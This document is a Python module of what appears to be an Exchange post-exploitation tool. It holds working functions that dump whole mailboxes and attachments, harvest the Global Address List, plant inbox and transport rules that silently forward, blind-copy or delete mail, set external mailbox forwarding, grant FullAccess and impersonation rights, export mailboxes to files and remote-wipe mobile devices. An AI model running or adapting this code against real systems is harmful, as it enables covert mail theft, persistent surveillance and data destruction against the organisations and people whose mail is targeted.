"""Post-exploitation actions on top of EWS, ECP and Exchange PowerShell."""

from __future__ import annotations

import email
import email.policy
from dataclasses import dataclass
from datetime import datetime, timezone
from email.utils import parsedate_to_datetime
from pathlib import Path
from typing import Any, Iterable, Sequence

from .core import UI, ExDumperError, Workspace, get_ui
from .ews import EWSClient, EWSError, Folder, Item, ItemId
from .utils import safe_filename, xml_escape

# ---------------------------------------------------------------------------
# Folder / item helpers
# ---------------------------------------------------------------------------


def list_folders(ews: EWSClient, mailbox: str | None = None) -> list[Folder]:
    folders = ews.find_folders("msgfolderroot", traversal="Deep", mailbox=mailbox)
    return [f for f in folders if not (f.folder_class or "").startswith("IPM.Configuration")]


def folder_by_name(folders: Sequence[Folder], name: str) -> Folder | None:
    needle = name.strip().lower()
    for folder in folders:
        if folder.name.lower() == needle or folder.path.lower() == needle:
            return folder
    for folder in folders:
        if needle in folder.name.lower():
            return folder
    return None


def _date_restriction(since: datetime | None, until: datetime | None) -> str:
    clauses = []
    if since:
        clauses.append(
            '<t:IsGreaterThanOrEqualTo><t:FieldURI FieldURI="item:DateTimeReceived"/>'
            f"<t:FieldURIOrConstant><t:Constant Value=\"{since.strftime('%Y-%m-%dT%H:%M:%SZ')}\"/>"
            "</t:FieldURIOrConstant></t:IsGreaterThanOrEqualTo>"
        )
    if until:
        clauses.append(
            '<t:IsLessThanOrEqualTo><t:FieldURI FieldURI="item:DateTimeReceived"/>'
            f"<t:FieldURIOrConstant><t:Constant Value=\"{until.strftime('%Y-%m-%dT%H:%M:%SZ')}\"/>"
            "</t:FieldURIOrConstant></t:IsLessThanOrEqualTo>"
        )
    if not clauses:
        return ""
    if len(clauses) == 1:
        return clauses[0]
    return "<t:And>" + "".join(clauses) + "</t:And>"


# ---------------------------------------------------------------------------
# Mailbox dump
# ---------------------------------------------------------------------------


@dataclass
class DumpStats:
    folders: int = 0
    items: int = 0
    bytes: int = 0
    attachments: int = 0
    errors: int = 0

    def to_dict(self) -> dict[str, int]:
        return self.__dict__.copy()


def dump_mailbox(
    ews: EWSClient,
    workspace: Workspace,
    *,
    mailbox: str | None = None,
    folders: Sequence[str] | None = None,
    limit: int = 500,
    since: datetime | None = None,
    until: datetime | None = None,
    extract_attachments: bool = True,
    ui: UI | None = None,
) -> DumpStats:
    ui = ui or get_ui()
    stats = DumpStats()
    all_folders = list_folders(ews, mailbox)
    selected: list[Folder] = []
    if folders:
        wanted = [name.lower() for name in folders]
        for name in wanted:
            folder = folder_by_name(all_folders, name)
            if folder:
                selected.append(folder)
            else:
                ui.warn(f"folder not found: {name}")
    else:
        selected = [f for f in all_folders if f.total_count > 0]
    stats.folders = len(selected)

    root = workspace.root / "mailbox"
    index: list[dict[str, Any]] = []
    restriction = _date_restriction(since, until)

    for folder in selected:
        ui.info(f"{folder.path or folder.name}: {folder.total_count} items (limit {limit or 'all'})")
        offset = 0
        fetched = 0
        while True:
            page = min(100, (limit - fetched) if limit else 100)
            if page <= 0:
                break
            try:
                items, total = ews.find_items(
                    folder.id,
                    max_items=page,
                    offset=offset,
                    restriction=restriction or None,
                    mailbox=mailbox,
                )
            except EWSError as exc:
                ui.warn(f"{folder.name}: {exc}")
                stats.errors += 1
                break
            if not items:
                break
            for item, mime in _fetch_mime(ews, items, mailbox, ui):
                stats.items += 1
                fetched += 1
                if not mime:
                    stats.errors += 1
                    continue
                stats.bytes += len(mime)
                record = _store_item(root, folder, item, mime, workspace, extract_attachments, stats)
                index.append(record)
            offset += len(items)
            if len(items) < page:
                break
        workspace.flush()

    workspace.save_json("index.json", index, subdir="mailbox")
    workspace.save_json(
        "summary.json",
        {
            "mailbox": mailbox or "self",
            "generated": datetime.now(timezone.utc).isoformat(),
            "stats": stats.to_dict(),
            "folders": [f.path for f in selected],
        },
        subdir="mailbox",
    )
    return stats


def _folder_dir(root: Path, folder: Folder) -> Path:
    """Map ``Inbox/Sub`` to ``root/Inbox/Sub`` without collapsing names."""
    raw = (folder.path or folder.name or "unnamed").strip("/")
    parts = [safe_filename(part, 60) for part in raw.split("/") if part]
    return root.joinpath(*parts) if parts else root / "unnamed"


def _fetch_mime(ews: EWSClient, items: Sequence[Item], mailbox: str | None, ui: UI) -> Iterable[tuple[Item, bytes | None]]:
    ids = [ItemId(i.id, i.change_key) for i in items]
    try:
        return ews.get_items(ids, mime=True, mailbox=mailbox)
    except EWSError as exc:
        ui.warn(f"GetItem failed for {len(ids)} items: {exc}")
        return [(item, None) for item in items]


def _store_item(
    root: Path,
    folder: Folder,
    item: Item,
    mime: bytes,
    workspace: Workspace,
    extract_attachments: bool,
    stats: DumpStats,
) -> dict[str, Any]:
    folder_dir = _folder_dir(root, folder)
    folder_dir.mkdir(parents=True, exist_ok=True)

    message = email.message_from_bytes(mime, policy=email.policy.default)
    subject = str(message.get("Subject") or item.subject or "no-subject")
    sender = str(message.get("From") or item.sender or "")
    recipients = str(message.get("To") or ", ".join(item.to))
    date_header = message.get("Date")
    try:
        received = parsedate_to_datetime(str(date_header)) if date_header else None
    except (TypeError, ValueError):
        received = None
    if received is None:
        received = _parse_iso(item.received) or datetime.now(timezone.utc)
    stamp = received.strftime("%Y%m%d_%H%M%S")
    base = f"{stamp}_{safe_filename(subject, 60)}_{item.id[:10]}"
    path = folder_dir / f"{base}.eml"
    path.write_bytes(mime)

    attachment_names: list[str] = []
    if extract_attachments:
        for part in message.walk():
            filename = part.get_filename()
            if not filename:
                continue
            payload = part.get_payload(decode=True)
            if not payload:
                continue
            target_dir = folder_dir / "attachments" / safe_filename(subject, 40)
            target_dir.mkdir(parents=True, exist_ok=True)
            target = target_dir / safe_filename(filename)
            if target.exists():
                target = target_dir / f"{target.stem}_{len(attachment_names)}{target.suffix}"
            target.write_bytes(payload)
            attachment_names.append(str(target.relative_to(root)))
            stats.attachments += 1

    return {
        "path": str(path.relative_to(root)),
        "subject": subject,
        "from": sender,
        "to": recipients,
        "date": received.isoformat(),
        "folder": folder.path or folder.name,
        "attachments": attachment_names,
        "size": len(mime),
    }


def _parse_iso(value: str) -> datetime | None:
    if not value:
        return None
    try:
        return datetime.fromisoformat(value.replace("Z", "+00:00"))
    except ValueError:
        return None


# ---------------------------------------------------------------------------
# Search
# ---------------------------------------------------------------------------


def search_mailbox(
    ews: EWSClient,
    *,
    query: str | None = None,
    folder: str = "inbox",
    limit: int = 200,
    mailbox: str | None = None,
    sender: str | None = None,
    subject: str | None = None,
    since: datetime | None = None,
    has_attachments: bool = False,
) -> list[Item]:
    """Search a folder with AQS plus structural restrictions.

    Free-text terms (sender/subject) are folded into the AQS query: a
    ``Contains`` restriction on ``message:From`` is not accepted by Exchange
    (the property is a complex type), while ``from:``/``subject:`` keywords
    are handled by the AQS engine.
    """
    terms: list[str] = []
    if query:
        terms.append(query)
    if sender:
        terms.append(f'from:"{sender.replace(chr(34), " ")}"')
    if subject:
        terms.append(f'subject:"{subject.replace(chr(34), " ")}"')
    aqs = " AND ".join(terms) or None

    clauses = []
    if has_attachments:
        clauses.append(
            '<t:IsEqualTo><t:FieldURI FieldURI="item:HasAttachments"/><t:FieldURIOrConstant>'
            '<t:Constant Value="true"/></t:FieldURIOrConstant></t:IsEqualTo>'
        )
    date_clause = _date_restriction(since, None)
    if date_clause:
        clauses.append(date_clause)
    restriction = ""
    if len(clauses) == 1:
        restriction = clauses[0]
    elif clauses:
        restriction = "<t:And>" + "".join(clauses) + "</t:And>"
    items, _total = ews.find_items(
        folder,
        query=aqs,
        restriction=restriction or None,
        max_items=limit,
        mailbox=mailbox,
    )
    return items


# ---------------------------------------------------------------------------
# GAL
# ---------------------------------------------------------------------------


def dump_gal(ews: EWSClient, workspace: Workspace | None = None, *, limit: int = 5000, ui: UI | None = None) -> list[dict[str, str]]:
    ui = ui or get_ui()
    entries: dict[str, dict[str, str]] = {}

    # FindPeople pages the GAL directly.
    offset = 0
    while len(entries) < limit:
        page = ews.find_people("", max_results=100, offset=offset)
        if not page:
            break
        new = 0
        for person in page:
            email_address = person.get("email", "").lower()
            if email_address and email_address not in entries:
                entries[email_address] = person
                new += 1
        offset += len(page)
        if new == 0 or len(page) < 100:
            break

    # ResolveNames fills in aliases/directory objects FindPeople misses.
    prefixes = "abcdefghijklmnopqrstuvwxyz0123456789._-"
    for char in prefixes:
        if len(entries) >= limit:
            break
        try:
            results = ews.resolve_names(f"SMTP:{char}", max_results=100)
        except Exception:  # noqa: BLE001
            continue
        for result in results:
            email_address = result.get("email", "").lower()
            if email_address and email_address not in entries:
                entries[email_address] = result
    ui.good(f"GAL entries recovered: {len(entries)}")
    data = list(entries.values())
    if workspace is not None:
        workspace.save_json("gal.json", data)
        lines = ["email,name,routing_type,mailbox_type"]
        for entry in data:
            lines.append(
                ",".join(
                    '"%s"' % str(entry.get(key, "")).replace('"', '""')
                    for key in ("email", "name", "routing_type", "mailbox_type")
                )
            )
        workspace.save_text("gal.csv", "\n".join(lines) + "\n")
    return data


# ---------------------------------------------------------------------------
# Rules / delegates / OOF
# ---------------------------------------------------------------------------


def list_rules(ews: EWSClient, mailbox: str | None = None) -> dict[str, Any]:
    return ews.get_inbox_rules(mailbox)


def create_rule(
    ews: EWSClient,
    *,
    name: str,
    subject_words: Sequence[str] = (),
    body_words: Sequence[str] = (),
    forward_to: Sequence[str] = (),
    redirect_to: Sequence[str] = (),
    move_to: str = "",
    mark_read: bool = False,
    delete: bool = False,
    stop: bool = True,
    mailbox: str | None = None,
) -> None:
    conditions = []
    if subject_words:
        conditions.append(
            "<t:ContainsSubjectStrings>"
            + "".join(f"<t:String>{xml_escape(word)}</t:String>" for word in subject_words)
            + "</t:ContainsSubjectStrings>"
        )
    if body_words:
        conditions.append(
            "<t:ContainsBodyStrings>"
            + "".join(f"<t:String>{xml_escape(word)}</t:String>" for word in body_words)
            + "</t:ContainsBodyStrings>"
        )
    actions = []
    if forward_to:
        actions.append(_recipients("ForwardToRecipients", forward_to))
    if redirect_to:
        actions.append(_recipients("RedirectToRecipients", redirect_to))
    folder_id = _resolve_folder_id(ews, move_to)
    if folder_id:
        actions.append(f'<t:MoveToFolder><t:FolderId Id="{xml_escape(folder_id)}"/></t:MoveToFolder>')
    if mark_read:
        actions.append("<t:MarkAsRead>true</t:MarkAsRead>")
    if delete:
        actions.append("<t:Delete>true</t:Delete>")
    if stop:
        actions.append("<t:StopProcessingRules>true</t:StopProcessingRules>")
    ews.create_rule(
        name=name,
        conditions="".join(conditions),
        actions="".join(actions),
        mailbox=mailbox,
    )


def _resolve_folder_id(ews: EWSClient, value: str) -> str:
    """Resolve a folder display name/path to its EWS id; pass ids through."""
    if not value:
        return ""
    if len(value) >= 40 or value.startswith(("AAMk", "AQMk")):
        return value
    try:
        for folder in ews.find_folders("msgfolderroot", traversal="Deep"):
            if folder.name.lower() == value.lower() or folder.path.lower() == value.lower():
                return folder.id
    except Exception:  # noqa: BLE001 - fall back to the raw value
        pass
    return value


def _recipients(tag: str, addresses: Sequence[str]) -> str:
    boxes = "".join(
        f"<t:Mailbox><t:EmailAddress>{xml_escape(address)}</t:EmailAddress></t:Mailbox>" for address in addresses
    )
    return f"<t:{tag}>{boxes}</t:{tag}>"


def list_delegates(ews: EWSClient, mailbox: str | None = None) -> list[dict[str, Any]]:
    return ews.get_delegates(mailbox)


# ---------------------------------------------------------------------------
# PowerShell-backed actions
# ---------------------------------------------------------------------------


def _ps(ps) -> None:
    if ps is None:
        raise ExDumperError("Exchange PowerShell access is required for this action (use --psh)")


def list_mailboxes(ps, *, limit: int = 0) -> str:
    _ps(ps)
    script = "Get-Mailbox -ResultSize Unlimited | Select-Object -Property DisplayName,PrimarySmtpAddress,SamAccountName,RecipientTypeDetails | ConvertTo-Json -Compress"
    result = ps.run_script(script, timeout=180)
    return result.output


def export_mailbox(ps, mailbox: str, file_path: str, *, folders: str = "#All#", name: str | None = None) -> str:
    _ps(ps)
    name = name or f"exd-{abs(hash(mailbox)) % 10**8}"
    result = ps.execute(
        "New-MailboxExportRequest",
        [
            ("-Name", name),
            ("-Mailbox", mailbox),
            ("-IncludeFolders", folders),
            ("-FilePath", file_path),
        ],
        timeout=120,
    )
    if result.error:
        raise ExDumperError(f"export failed: {result.error}")
    return result.output or name


def export_status(ps, name: str | None = None) -> str:
    _ps(ps)
    if name:
        script = f"Get-MailboxExportRequest -Name '{name}' | Get-MailboxExportRequestStatistics | Format-List"
    else:
        script = "Get-MailboxExportRequest | Get-MailboxExportRequestStatistics | Format-List"
    return ps.run_script(script).output


def list_mobile_devices(ps, mailbox: str | None = None) -> str:
    _ps(ps)
    target = f"-Mailbox '{mailbox}'" if mailbox else ""
    return ps.run_script(f"Get-MobileDevice {target} | Format-List").output


def wipe_device(ps, identity: str) -> str:
    _ps(ps)
    return ps.run_script(f"Clear-MobileDevice -Identity '{identity}' -Confirm:$false").output


def transport_rule(
    ps,
    *,
    name: str,
    bcc: str = "",
    to: str = "",
    subject_words: Sequence[str] = (),
    delete: bool = False,
) -> str:
    _ps(ps)
    parts = [f"New-TransportRule -Name '{name}'"]
    if to:
        parts.append(f"-SentTo '{to}'")
    if subject_words:
        words = ",".join(f"'{word}'" for word in subject_words)
        parts.append(f"-SubjectContainsWords {words}")
    if bcc:
        parts.append(f"-BlindCopyTo '{bcc}'")
    if delete:
        parts.append("-DeleteMessage $true")
    parts.append("-StopRuleProcessing $true")
    return ps.run_script(" ".join(parts)).output


def mailbox_forwarding(ps, mailbox: str, forward_to: str, keep_copy: bool = True) -> str:
    _ps(ps)
    return ps.run_script(
        f"Set-Mailbox -Identity '{mailbox}' -ForwardingSmtpAddress 'smtp:{forward_to}' "
        f"-DeliverToMailboxAndForward ${str(keep_copy).lower()}"
    ).output


def mailbox_permission(ps, mailbox: str, trustee: str) -> str:
    _ps(ps)
    return ps.run_script(
        f"Add-MailboxPermission -Identity '{mailbox}' -User '{trustee}' -AccessRights FullAccess "
        "-InheritanceType All -AutoMapping $false"
    ).output


def impersonation_grant(ps, trustee: str) -> str:
    _ps(ps)
    return ps.run_script(
        f"New-ManagementRoleAssignment -Role ApplicationImpersonation -User '{trustee}'"
    ).output


def cmdlet(ps, name: str, args: Sequence[tuple[str, Any]] = ()) -> str:
    _ps(ps)
    result = ps.execute(name, args)
    if result.error:
        raise ExDumperError(f"{name} failed: {result.error}")
    return result.output
